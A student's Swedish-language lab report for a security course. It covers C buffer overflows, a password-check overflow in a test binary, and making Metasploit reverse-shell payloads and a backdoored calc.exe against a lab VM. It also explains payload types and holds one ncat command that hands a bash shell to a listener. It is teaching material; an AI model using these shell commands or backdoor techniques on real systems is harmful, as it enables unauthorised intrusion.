## 4 Buffer-overflow attacks and exploit frameworks

### 4.1.1 Theoretical question

**According to the articles and RSA video above, what are the common problems with C/C++ which allow buffer overflows?**
C och C++ ger programmeraren direkt tillgång till minnet, vilket är anledningen att språken kan ge väldigt hög prestanda.  
Men det kan ju ställa till problem med, tex om man skriver förbi sista index i en array.  
Detta kan göras eftersom det saknas bounds checking.  
Det finns flera funktioner som kan göra detta, inkluderande `strcat()`, `strcpy()`, `sprintf()`, och `vsprintf()`.  
Om man tar ett väldigt simpelt exempel.
`char password[10];`  
`char admin;`  
Där tanken är att admin sätts till 1 om man loggar in med ett adminkonto så går det i praktiken att ange lösenordet 12345678901 och eftersom det är 11 tecken, så hamnar 1:an på slutet utanför det minnesplatser som allokerats för password[] ochg kan i praktiken då hamna i den minnetplats som allokerats av admin, man får alltså adminrättigheter.

Sedan finns risken för shell code, där angriparens egen maskinkod hamnar i minnet och exekveras genom en manipulerad returnadress.

Men det vanligaste problemet med buffer overflows är att programmet bara krashar.  
Att krasha ett program är relativt enkelt. I mitt exempel så hade 1:an från password hade troligtvis bara orsakt en krash.

### 4.1.2 Gnu/Linux Tasks

![alt text](Bilder/1.png)

Little endian är inte min vän. Det tog för lång tid att inse att jag missade det..

### 4.1.3 Windows (or GNU/Linux / macOS) Task
**a)**  
Tog mig väldigt snabbt in med  
`.\buffertest2022.exe db.txt admin admin`  
och då följde denna ganska snabbt efter  
`.\buffertest2022.exe db.txt admin 1111111111`  
och då följde av bara farten  
`.\buffertest2022.exe db.txt adminadmin 11111`  
och försöket efter blev på  
`.\buffertest2022.exe db.txt aaaaaaaaaa aaaaa`  

Ska säga att jag tyckte det var lite otydlig uppgift. Förstod inte om jag skulle black boxa den eller inte. Står att man inte ska läsa .ccp och .txt.  
Sen står det att man ska debugga och source code review.  
Hade jag inte löst den så snabbt som jag gjorde hade jag nog börjat titta på koden istället.

**b)**  
Inte ett problem i koden, men admin admin är ju aldrig bra som credentials. Det hade eventuellt tagit mycket längre tid för mig om jag inte hade hittat user så snabbt och kunde börja fokusera på lösenordet och då ganska omgående hitta att det rörde sig om 16 tecken. Fast jag tror jag hade hittat det relativt snabbt ändå.
Men så felet i koden är att `sprintf()` inte kontrollerar bufferstorleken, som är satt till 16, vilket betyder att om jag skickar in 16 tecken så kommer vi börja skriva i minnet.
Och på nästa plats i minnet ligger checken för om inloggningen lyckades eller inte.
Lösningen är att lägga till en kontroll att inmatningen får plats i buffer.

### 4.2.1 Executable payload creation

**a)**  
![alt text](Bilder/2.png) 

`-f exe` talar om att vi skapar en exe, så den blir körbar på windows.  
`-o msf_shell_rev_tcp1.exe` -o för vart vår output landar.  
Jag körde inte till /root/ för jag missadde sudo och orkade inte fixa.. :)

![alt text](Bilder/3.png)

**b)**
![alt text](Bilder/4.png) 

![alt text](Bilder/5.png) 

**c)**
`windows/shell_reverse_tcp`  
Non-staged - Hela payloaden skickas. All kod finns i .exe. Fungerar direkt mot netcat som listener.  
Större risk att antivirus upptäcker det.

`windows/shell/reverse_tcp`  
Staged - skickar bara en liten stager-exe. Ansluter till angriparen och laddar ned payloaden.
Mindre risk att antivirus upptäcker, men behöver metasploit som listener.

**d)**
![alt text](Bilder/6.png) 

![alt text](Bilder/7.png)


**Notis**  
Jag ser nu att jag har angett fel LHOST i alla tre. 192.168.160.131 är offrets eget IP, inte till min kali. Jag skulle alltså inte kunna använda mig av dem. Skulle jag försöka hacka windowsdatorn med filerna skulle den bara försöka ansluta till sig själv.. Jag orkar inte göra om bara för det så jag slänger in notisen som bevis på att jag i alla fall vet om det.  
LHOST = local host = attackerarens IP.  
RHOST = remote host = offrets IP.

**e)** 

![alt text](Bilder/8.png)

Okej mycket samma sak på olika vis. Så varje unik metod förklaras lite mer, sedan får upprepande bara vad som skiljer sig.

`windows/meterpreter/bind_ipv6_tcp`  
Bind - öppnar en port hos offret och väntar på att angriparen ska ansluta via den.  
Denna är för anslutning genom IPv6 TCP.  

`windows/meterpreter/bind_nonx_tcp`  
Bind - anpassad för hårdvarubaserat minnesskydd, ansluter genom IPv4 TCP.  

`windows/meterpreter/bind_tcp`  
Bind - ansluter genom IPv4 TCP.  

`windows/meterpreter/find_tag`  
Find - använder en redan etablerad anslutning från en annan payload.  

`windows/meterpreter/reverse_ipv6_tcp`  
Reverse - offret ansluter tillbaka till angriparen. Denna via IPv6 TCP.  

`windows/meterpreter/reverse_nonx_tcp`  
Reverse - anpassad för hårdvarubaserat minnesskydd, ansluter genom IPv4 TCP.  

`windows/meterpreter/reverse_ord_tcp`  
Reverse - en liten stager som använder redan laddade funktioner i minnet. Används när det är ont om utrymme i exploiten.

`windows/meterpreter/reverse_tcp`  
Reverse - ansluter genom IPv4 TCP.

`windows/meterpreter/reverse_tcp_allports`  
Reverse - ansluterer genom IPv4 TCP, testar alla portar i ett försök att kringgå brandvägg.

`windows/metsvc_bind_tcp`  
Bind - används för att återansluta till offret.

`windows/patchupmeterpreter/bind_tcp`  
Bind - en version av bind som finns för bakåtkompatiblilitet för gamla exploits.

### 4.2.2 Connect to the exploit and PDF exploits

![alt text](Bilder/9.png)

Fick inte igång adobe 9.3.0 på win-vm.  
Så jag gjorde en ny calc backdoor med rätt ip för att ta mig in den vägen istället. Och som vanligt, när jag är för lat med något så får jag ändå göra jobbet senare.. Lär mig aldrig.

![alt text](Bilder/10.png)

Men den ville inte  ge mig någon anslutning. Kollade i event handler hos offret och såg att den krashade direkt vid start. Felsökte lite och såg att det kunde vara att jag skulle köra x64 payload istället, så testade det. 

![alt text](Bilder/11.png)

Fungerade inte det heller. Testade med notepad istället men samma fel där, bilden försvann däremot.. Gav upp att använda templates och gick på att bara skapa en rå fil istället.

![alt text](Bilder/12.png)

Och där var det bingo. Körde ncat när jag testade de olika metoderna för enkelhetens skull.

![alt text](Bilder/13.png)

Och när jag visste att det lirade så klunde jag köra igång genom metasploit för att få med meterpreter.

![alt text](Bilder/14.png)

Och sen fick jag igång en via shell med.

![alt text](Bilder/15.png)

### 4.3 A simple stack based 64-bit buffer overflow/overrun exploit (Teacher Guided)

`ncat 127.0.0.1 4444 -e /bin/bash`
![alt text](Bilder/16.png)

`r < buffer.txt`
![alt text](Bilder/17.png)

![alt text](Bilder/18.png)

### 4.7 Lab feedback
**a)**  
Rolig labb att göra. Bra steg från tidigare. Jag har kört en hel del timmar try hack me sen kursstar och känner att jag hade mycket med mig därifrån. Var redan hemma i metasploit så bara overflow jag behövde sätta mig in i och det var bra material för det.

Sen skulle jag vilja ha en feedback från dig.   
För projektet tänkte jag sätta upp en opatchad win server och köra en attack mot, för att visa hur enkelt det är att ta sig in genom metasploit och hur viktigt det är att uppdatera sina system.
Är det en bra nivå på det?